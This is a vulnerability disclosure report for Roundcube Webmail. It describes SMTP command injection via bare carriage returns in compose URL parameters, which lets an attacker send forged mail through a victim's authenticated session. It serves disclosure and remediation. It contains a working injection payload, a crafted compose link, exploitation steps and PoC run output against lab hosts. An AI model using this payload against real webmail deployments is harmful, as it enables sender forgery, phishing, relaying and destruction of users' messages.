# Roundcube Webmail: SMTP command injection via a bare CR in compose parameters — a second, attacker-authored message sent through the victim's authenticated submission session

**Project:** Roundcube Webmail — https://github.com/roundcube/roundcubemail
**Components:**
* `program/actions/mail/compose.php` — every GET parameter is copied into the compose session unfiltered
* `program/include/rcmail_sendmail.php` — the values are written into outgoing headers unfiltered
* `vendor/pear/mail_mime/Mail/mimePart.php:931` — the header folding regex only recognises `\r?\n`
* `vendor/pear/net_smtp/Net/SMTP.php` — `quotedata()` dot-stuffs **before** it normalises newlines

**Vulnerability class:** CWE-93 (Improper Neutralization of CRLF Sequences) / CWE-74 → SMTP smuggling (CWE-441 from the MTA's perspective: the submission channel emits commands its client never intended)
**CVSS 3.1:** **7.4 High** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:N/I:H/A:N`

---

## 1. Vulnerability principle

A lone carriage return (`%0D`, not `%0D%0A`) travels from a URL parameter into the SMTP `DATA` stream without ever being normalised, and at the last step defeats `Net_SMTP`'s dot-stuffing. The result is that a plain `.` line is delivered to the SMTP server while the message is still being sent, which ends `DATA` early. Everything after it is interpreted by the SMTP server as **commands**.

The attacker's payload therefore becomes a complete second SMTP transaction — `MAIL FROM`, `RCPT TO`, `DATA`, headers, body, `.` — executed by the **victim's** already-authenticated submission connection. The webmail application believes it is sending one message to the address the user typed; the mail server receives two, the second authored entirely by the attacker.

Three independent defects are needed, and each is a defect on its own:

1. **`compose.php` copies every GET parameter into the session verbatim.** No CR/LF filter, no length limit. A page the victim opens with a crafted query string is enough.
2. **Mail_mime folds headers with `/\r?\n[\s\t]*/`.** A lone `\r` is not a line ending by that regex, so it passes to the wire untouched. (The payload is built from lone `\r`s for exactly this reason; control C1 shows that the same bytes written with real CRLFs are folded away and do nothing.)
3. **`Net_SMTP::quotedata()` normalises newlines *after* dot-stuffing.** `'/^\./m'` anchors on `\n` only, so a `.` following a lone `\r` is never doubled; the next statement turns that lone `\r` into `\r\n`, producing a line whose entire content is `.`, i.e. end-of-DATA.

The third defect is in the SMTP client library and is present in the version bundled by the latest release and in the library's current trunk as well.

## 2. Impact

The victim's mail account is turned into a spoofing and abuse channel the victim did not authorise, and the injected message leaves **no copy in their Sent folder** because it is a separate SMTP transaction from the one the application tracks.

* **Sender forgery.** The injected session can use any `MAIL FROM:` (demonstrated with both `MAIL FROM:<c@l>` and the null sender `MAIL FROM:<>`) and set any `From:` header. In the recorded run the recipient saw `From: ceo@lab.local` on mail submitted by `alice`'s authenticated connection.
* **Arbitrary recipient.** The message goes to an address that never appears in the victim's compose form — in the recording, `mallory@lab.local`, while the form said `bob@lab.local`.
* **Relay.** In a companion measurement on the same stack, `RCPT TO:<p@x.invalid>` was accepted and Postfix created an outbound queue item for a domain it does not host (the application's local connection is covered by `mynetworks`) — the behaviour that, with a real external domain, means the server relays.
* **Evasion.** The forged message bypasses application-layer anti-spoofing controls because it is not produced by the application's send path at all; it is typed directly into the SMTP conversation.
* **Message destruction.** Because `DATA` ends early, the message the victim actually wrote is truncated at the injection point: in every positive leg the intended recipient received a header-only artefact with no header/body separator and no body, whereas both controls delivered a normal message with an intact body.

This is not remote code execution and it does not read anything out. It is a high-integrity-impact spoofing/phishing primitive delivered from the victim's own authenticated account, plus destruction of that victim's outgoing message.

## 3. Affected versions

| | 1.6.19 | 1.7.4 |
|---|---|---|
| `compose.php` — `request2param` call | `:72` | `:75` |
| `compose.php` — `in-reply-to` → `reply_msgid` | `:303-304` | `:300-301` |
| `compose.php` — `references` | `:307-308` | `:303-305` |
| `rcmail_sendmail.php` — `In-Reply-To` / `References` / `Message-ID` | `:201-204` | `:209-212` (`message-id` at `:175-176` / `:184`) |
| `mail_mime` | 1.10.13 | 1.10.13 |
| `Mail/mimePart.php` folding regex | `:931` | `:931` (identical text) |
| `net_smtp` | **1.10.1** | **1.12.2** |
| `Net/SMTP.php` — `quotedata()` | `:1194-1202` | `:1484-1492` (identical text) |
| verified end to end | **yes** (2026-10-17) | **yes** (2026-10-17) |

The three relevant code blocks are byte-identical in both releases, and the affected dependency (`net_smtp`) has the same statement order in its current release and in its trunk. **No version fixes this**, and the report does not claim a fixed version. Releases before 1.6.19 were not run and are not claimed.

## 4. CVSS 3.1 and severity

```
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:N/I:H/A:N   ->  7.4  High
```

* `AV:N` / `AC:L` — one crafted link and one ordinary "Send"; the payload is fixed and deterministic.
* `PR:N` — the attacker needs no account on the target. The privileges that make the attack powerful are the **victim's**, which `UI:R` accounts for.
* `UI:R` — the victim must open the link and press Send. This is **not** a zero-click attack.
* `S:C` — the impact leaves the webmail application's own security authority: the injected message is accepted by a separate component (the MTA/submission service) as an independent envelope the application never authorised, with a sender identity of the attacker's choosing.
* `C:N` — nothing is read out.
* `I:H` — arbitrary forged mail from a trusted internal submission channel, with an arbitrary envelope sender and recipient and modified `From:`/`Subject:`/body.
* `A:N` — the victim's own outgoing message is truncated, but the availability of the application or of stored data is not affected. A reviewer who counts the loss of that message as an availability impact would use `A:L` (8.2).

Severity is **High**: unauthenticated attacker, but requires one click and one Send, and yields no read access and no code execution.

## 5. Preconditions

| # | Condition | Note |
|---|---|---|
| P1 | the attacker can induce the victim to open a crafted URL | a plain GET to `?_task=mail&_action=compose&…`; **no CSRF token is required to create the compose session** |
| P2 | the victim presses "Send" on the compose window that opens | the only interactive step |
| P3 | the deployment reaches the webmail's own SMTP submission service as a normal client | standard configuration; the injected transaction inherits the submission service's privileges for the application's local connection |
| P4 | nothing else | no account for the attacker, no plugin, no admin access, no knowledge of the victim's password |

Two facts that bound the strongest consequences:

* The injected message uses the **submission service's** authorisation for the application's source address. On the measured stack that is `mynetworks = 127.0.0.0/8` with `smtpd_relay_restrictions = permit_mynetworks, reject` — the ordinary layout for a webmail server submitting through the local MTA, which is also what `smtp_host = localhost` produces. A submission service that restricts recipients to its own domain would not relay externally; that variant was not measured and is not claimed.
* The sender the forged mail purports to come from need not be one the submission service recognises. Measured on the same stack with sender login binding enabled (`smtpd_sender_login_maps` populated, `smtpd_sender_restrictions = reject_sender_login_mismatch`, restriction confirmed in force via `postmap -q`), all three envelope geometries were still accepted and produced their own queue items, with zero `Sender address rejected` lines in the same window. Scope limitation: that stack has `smtpd_sasl_auth_enable = no` and the webmail submits without SMTP AUTH; a deployment forcing SASL on submission was not measured.

## 6. Exploitation steps

1. Build the payload (lone CRs, one `.` line, a second transaction, and a `QUIT` so the remainder of the original headers is never read):

   ```
   A \r . \r MAIL FROM:<> \r RCPT TO:<mallory@example.com> \r DATA \r
   From: ceo@example.com \r Subject: <anything> \r \r <body> \r . \r QUIT
   ```

2. Send it as a query parameter of a compose URL and give the link to the victim:

   ```
   GET /?_task=mail&_action=compose&in-reply-to=<url-encoded payload>  HTTP/1.1
   ```

   A compose window opens, addressed as the victim sees fit; the payload is already in the session.

3. The victim types a message to their real recipient and presses **Send**.

4. Two SMTP transactions leave the victim's submission connection. The first is truncated at the injected `.`; the second delivers the attacker's message with the forged `From:` to the attacker's recipient. The MTA records the second as `improper command pipelining after DATA` — its own name for "commands where message data was expected".

5. Nothing else is required. The forged message is not in the victim's `Sent` folder, because the application is not tracking that transaction.

## 7. SINK code

SINK 1 — the compose session stores parameters unfiltered. `program/actions/mail/compose.php:75` (1.7.4) / `:72` (1.6.19):

```php
$params = rcube_utils::request2param(rcube_utils::INPUT_GET, 'task|action', true);
```

`program/lib/Roundcube/rcube_utils.php:387-400` (1.7.4) / `:392-405` (1.6.19):

```php
public static function request2param($mode = null, $ignore = 'task|action', $allow_html = false)
{
    $out = [];
    $src = $mode == self::INPUT_GET ? $_GET : ($mode == self::INPUT_POST ? $_POST : $_REQUEST);

    foreach (array_keys($src) as $key) {
        $fname = $key[0] == '_' ? substr($key, 1) : $key;
        if ($ignore && !preg_match('/^(' . $ignore . ')$/', $fname)) {
            $out[$fname] = self::get_input_value($key, $mode, $allow_html);   // no CR/LF filter
        }
    }

    return $out;
}
```

Two parameters are promoted into outgoing header values with `trim()` only (`compose.php:300-305`, 1.7.4; `:303-308`, 1.6.19):

```php
if (!empty(self::$COMPOSE['param']['in-reply-to'])) {
    self::$COMPOSE['reply_msgid'] = '<' . trim(self::$COMPOSE['param']['in-reply-to'], '<> ') . '>';
}

if (!empty(self::$COMPOSE['param']['references'])) {
    self::$COMPOSE['references'] = self::$COMPOSE['param']['references'];
}
```

`trim($value, '<> ')` removes angle brackets and spaces; it does not remove `\r`, `\n` or `\0`.

`program/include/rcmail_sendmail.php:209-212` (1.7.4) / `:201-204` (1.6.19):

```php
'In-Reply-To'  => $this->data['reply_msgid'] ?? null,
'References'   => $this->data['references'] ?? null,
'Message-ID'   => $message_id,

// the three values immediately above them in the same array ARE filtered:
'Organization' => preg_replace('/[\r\n]+/', ' ', $identity_arr['organization']),
```

That last line is upstream's own fix for this class, applied to `Subject`, `Organization` and recipient display names and **not** to `In-Reply-To`, `References` or `Message-ID`.

SINK 2 — the folding regex does not know about a lone CR. `vendor/pear/mail_mime/Mail/mimePart.php:931` (mail_mime 1.10.13, bundled by 1.6.19 and 1.7.4):

```php
$part = preg_replace('/\r?\n[\s\t]*/', $eol . ' ', $part);
```

`In-Reply-To`, `References` and `Message-ID` are in Mail_mime's `$other_headers` set (`:897-905`); the value is split on spaces, trimmed, re-joined and folded with `wordwrap($value, 76, $eol . ' ')` (`:997`). A `\r\n` inside the value becomes a harmless continuation line; a lone `\r` survives.

SINK 3 — the order of operations inside `quotedata()`. `vendor/pear/net_smtp/Net/SMTP.php:1484-1492` (net_smtp 1.12.2, 1.7.4) / `:1194-1202` (1.10.1, 1.6.19):

```php
public function quotedata(&$data)
{
    /* Because a single leading period (.) signifies an end to the data,
     * legitimate leading periods need to be "doubled" ('..'). */
    $data = preg_replace('/^\./m', '..', $data);

    /* Change Unix (\n) and Mac (\r) linefeeds into CRLF's (\r\n). */
    $data = preg_replace('/(?:\r\n|\n|\r(?!\n))/', "\r\n", $data);
}
```

The first statement is supposed to guarantee that the second can never produce a bare `.` line. Because `/^\./m` matches only at the start of the subject or immediately after `\n`, a `.` preceded by a lone `\r` is never doubled — and the second statement then converts that `\r` into `\r\n`, manufacturing exactly the sequence the first statement existed to prevent. Reversing the two statements fixes it.

## 8. SOURCE code

```php
// program/actions/mail/compose.php:75 (1.7.4) / :72 (1.6.19)  -- the entry point
$params = rcube_utils::request2param(rcube_utils::INPUT_GET, 'task|action', true);
```

The whole URL query string is the source: everything except `task` and `action` is taken, including parameters the application does not otherwise recognise. The parameter carrying the payload is:

```
GET /?_task=mail&_action=compose&in-reply-to=<url-encoded payload>   HTTP/1.1
```

`rcube_utils::get_input_value()` with `$allow_html = true` runs the value through `rcube_charset::clean()` — a UTF-8 validity filter that leaves a lone `\r` untouched, since a lone `\r` is a legal UTF-8 code point. Nothing in this path rejects control characters.

The second source, used by the `V3` leg below, is the `message-id` parameter, which takes the same route to a different outgoing header (`rcmail_sendmail.php:184` / `:212`).

## 9. Call stack

```
GET /?_task=mail&_action=compose&in-reply-to=<A%0D.%0DMAIL FROM:<>%0DRCPT TO:<mallory>%0DDATA%0D...>
  (anonymous GET; no CSRF token is needed to create the compose session)
  rcmail_action_mail_compose::run()        program/actions/mail/compose.php
    rcube_utils::request2param(INPUT_GET, 'task|action', true)      compose.php:75 / :72   <-- SOURCE
    $_SESSION['compose_data_<id>']['param'] = $params               (stored verbatim)
    self::$COMPOSE['reply_msgid'] = '<'.trim($param['in-reply-to'],'<> ').'>'   compose.php:301 / :304  <-- SINK 1

(victim presses Send)
POST /?_task=mail&_action=send&_id=<id>
  rcmail_action_mail_send::run()           program/actions/mail/send.php
    rcmail_sendmail::headers_input()       program/include/rcmail_sendmail.php
      'In-Reply-To' => $this->data['reply_msgid'] ?? null          sendmail.php:209 / :201
      'References'  => $this->data['references']  ?? null          sendmail.php:210 / :202
      'Message-ID'  => $message_id                                 sendmail.php:212 / :204
      vendor/pear/mail_mime/Mail/mimePart.php:931  folding /^\r?\n[\s\t]*/ -> lone \r survives   <-- SINK 2
    rcube_smtp::send_message()             program/lib/Roundcube/rcube_smtp.php
      Net_SMTP::data()  ->  quotedata($data)   Net/SMTP.php:1484 / :1194                        <-- SINK 3
        preg_replace('/^\./m', '..', $data)          (a '.' after a lone \r is NOT doubled)
        preg_replace('/(?:\r\n|\n|\r(?!\n))/', "\r\n", $data)   (the lone \r becomes \r\n)
        -> the wire carries:  \r\n . \r\n MAIL FROM:<...> \r\n RCPT TO:<...> \r\n DATA \r\n ...
      (from here the MTA executes the attacker's commands inside the victim's authenticated session)
```

## 10. Python PoC and dynamic verification

**File:** `poc.py` (this directory). Standalone; requires `requests`, otherwise the standard library (`imaplib`, `ssl`, `subprocess`). It performs the whole attack through the web UI and verifies the result with two oracles that do not depend on the application's output:

1. **the attacker-chosen recipient's INBOX, read directly over IMAP** — a mailbox that appears nowhere in the victim's compose form;
2. **the MTA's own log**, showing the envelope of a queue item the application never requested.

```bash
python3 poc.py                                                          # 1.6.19 (defaults)
python3 poc.py --url http://localhost:8083 --imap-port 1146 \
               --container rcprod2-mail                                 # 1.7.4
python3 poc.py --help
```

| Leg | Parameter | Envelope sender | Expected |
|---|---|---|---|
| **V1** | `in-reply-to` | `MAIL FROM:<c@l>` (forged, non-null) | delivered to the attacker's recipient |
| **V2** | `in-reply-to` | `MAIL FROM:<>` (null sender) | delivered |
| **V3** | `message-id` | `MAIL FROM:<>` (a second outbound header carries the same payload) | delivered |
| **C1** | `in-reply-to` | — | **nothing** — identical bytes with every lone CR replaced by a real CRLF; Mail_mime folds it away |
| **C2** | `in-reply-to` | — | **nothing** — identical bytes minus the single `.`; header injection still happens, but `DATA` never terminates |

Each leg purges the marker from every mailbox it touches before it runs, so a leg can only observe a message it caused itself. For every leg the PoC also reports what the address the victim actually typed received, which is how the destruction of the victim's own message is measured rather than asserted. Exit code 0 = the injected message was delivered in at least one positive leg and in neither control.

Recorded run, 2026-10-17. Both official releases, same payload, same day. Complete production chain in both cases: `nginx → php-fpm → Roundcube (rcube_smtp / Net_SMTP) → Postfix (smtpd) → LMTP → Dovecot`. The attack surface is HTTP only; the recipient side is read directly over IMAP, never through the application.

**Official Roundcube 1.6.19:**

```
[*] webmail        : http://localhost:8085
[*] victim         : alice@lab.local  (clicks one link, presses Send)
[*] form recipient : bob@lab.local
[*] injected to    : mallory@lab.local   <-- never appears in the victim's form

[V1] bare CR, forged non-null envelope sender  MAIL FROM:<c@l>
     GET /?_action=compose&in-reply-to=<payload>  -> HTTP 200, compose id=5553330476ad28c7957509
     -> mallory's INBOX (a mailbox the victim never addressed): DELIVERED
        delivered From    : ceo@lab.local
        delivered Subject : INJ-R1-V1
        forged body present: True
     -> bob@lab.local (the address in the victim's form): a header-only message arrived -- NO header/body separator

[V2] bare CR, NULL envelope sender  MAIL FROM:<>
     -> mallory's INBOX: DELIVERED   From: ceo@lab.local   Subject: INJ-R1-V2
     -> bob@lab.local: a header-only message arrived -- NO header/body separator

[V3] bare CR carried by `message-id`, null sender
     -> mallory's INBOX: DELIVERED   From: ceo@lab.local   Subject: INJ-R1-V3
     -> bob@lab.local: a header-only message arrived -- NO header/body separator

[C1] CONTROL A: identical bytes but every bare CR is a real CRLF -> Mail_mime folds it away
     -> mallory's INBOX: nothing
     -> bob@lab.local: a message arrived, body = 19 byte(s)

[C2] CONTROL B: identical bytes MINUS the lone dot -> header injection only, DATA never terminates
     -> mallory's INBOX: nothing
     -> bob@lab.local: a message arrived, body = 16 byte(s)

[D] MTA log (queue items the application never asked for)
    Oct 16 20:43:37 mail postfix/smtpd[16699]: improper command pipelining after DATA
      from unknown[127.0.0.1]: From:\r\n ceo@lab.local\r\nSubject: INJ-R1-V1\r\n\r\nINJ-R1-BODY\r\n.\r\nQUIT>
    Oct 16 20:43:38 ... INJ-R1-V2 ...
    Oct 16 20:43:38 ... INJ-R1-V3 ... QUIT\r\nX-Sender: alice@

  V1 : DELIVERED   V2 : DELIVERED   V3 : DELIVERED   C1 : nothing   C2 : nothing
```

**Official Roundcube 1.7.4** (same script, `--url http://localhost:8083 --imap-port 1146 --container rcprod2-mail`):

```
[V1] -> mallory's INBOX: DELIVERED   From: ceo@lab.local   Subject: INJ-R2-V1
[V2] -> mallory's INBOX: DELIVERED   Subject: INJ-R2-V2
[V3] -> mallory's INBOX: DELIVERED   Subject: INJ-R2-V3
[C1] -> mallory's INBOX: nothing ;  bob@lab.local: a message arrived, body = 19 byte(s)
[C2] -> mallory's INBOX: nothing ;  bob@lab.local: a message arrived, body = 16 byte(s)

[D] Oct 16 20:43:59 mail postfix/smtpd[54831]: improper command pipelining after DATA
      from localhost[127.0.0.1]: From:\r\n ceo@lab.local\r\nSubject: INJ-R2-V1\r\n\r\nINJ-R2-BODY\r\n.
```

(The marker labels in the transcript above are normalised to `R1`/`R2`; they are PoC `--marker` values and carry no meaning. Everything else is verbatim. Container clocks run in UTC; the host clock on the day of the run was 2026-10-17.)

What the evidence establishes:

* **the forged message is real mail, not an application artefact** — fetched from the attacker-chosen mailbox over IMAP as raw delivered bytes, with `From: ceo@lab.local`, the attacker's subject and body;
* **the recipient was never in the victim's form** — the compose submission addresses `bob@lab.local` only, in every leg;
* **the MTA names the mechanism itself** — `improper command pipelining after DATA` is Postfix's term for commands arriving where message data was expected, and the log line contains the injected bytes;
* **C2 is the decisive control** — removing exactly one character (the lone `.`) keeps the header injection intact yet produces no second message, separating header injection from protocol-level DATA termination;
* **C1 shows the payload needs lone CRs** — the same bytes with real CRLFs are folded away by Mail_mime;
* **the victim's own message is destroyed** — in all positive legs the intended recipient got a header-only artefact, versus intact bodies of 19 and 16 bytes in the two controls.

## 11. Remediation

Any one of these three breaks the chain.

1. **Roundcube, at the header boundary (the correct place).** `rcmail_sendmail::headers_input()` should apply the same normalisation upstream already applies to `Subject`, `Organization` and recipient display names to all outbound header values it builds:

   ```php
   $value = preg_replace('/[\x00-\x1F]+/', ' ', $value);
   ```

   That covers `In-Reply-To`, `References`, `Message-ID` and `From` at once.
2. **Roundcube, at the input boundary (defence in depth).** `compose.php`, before the `param` array is written into the compose session, should strip control characters from every value (`compose.php:300-305` / `:303-308`).
3. **The SMTP client library (fixes the primitive for every consumer).** `Net_SMTP::quotedata()` must normalise line endings **before** dot-stuffing — swap the two `preg_replace()` calls, or use a single pass that doubles a leading period in every line after normalisation. The current order makes the guarantee in the first statement's comment unachievable.

Operationally: constrain the submission service so the application's local connection is not authorised to relay to arbitrary domains, and do not rely on sender login binding alone — it was measured not to stop any of the three envelope geometries on the standard local-submit layout.

## 12. Honest boundaries

* **Not zero-click and not unauthenticated.** The victim must open a link and press Send. The attacker gains no account and no code execution.
* **The relay/impact legs were measured on one stack layout** — webmail and MTA co-located, the application submitting through the local MTA, `mynetworks` covering the loopback connection, `smtpd_sasl_auth_enable = no` and no SMTP AUTH from the application. A submission service that restricts recipients, or forces SASL authentication, was not measured. The measurement used a reserved-TLD recipient (`.invalid`), so the evidence is a **created queue item** — the server took the message over as outbound mail — not proof that a third-party domain accepted it.
* **The payload geometry is fixed, not general.** The fold can only occur at a space, so the injected command block must be short and positioned so no fold lands inside a command. This is a constraint on the payload, not a limitation of the vulnerability; a payload violating it is rejected by the MTA (`501`/`500`).
* **Not exhaustive.** Contexts not re-run: 8-bit or binary bodies, attachments, multiple recipients, and the chunked `quotedata()` call paths used for larger messages.
* **No browser-based end-to-end run.** Reachability was exercised as the PoC does it — a token-less GET to `_action=compose` followed by the application's own `_action=send` — not by driving a real browser through the UI.
* **Cross-version claim is limited to the two releases run end to end** plus a line-by-line comparison of the three code blocks and the dependency versions in §3.
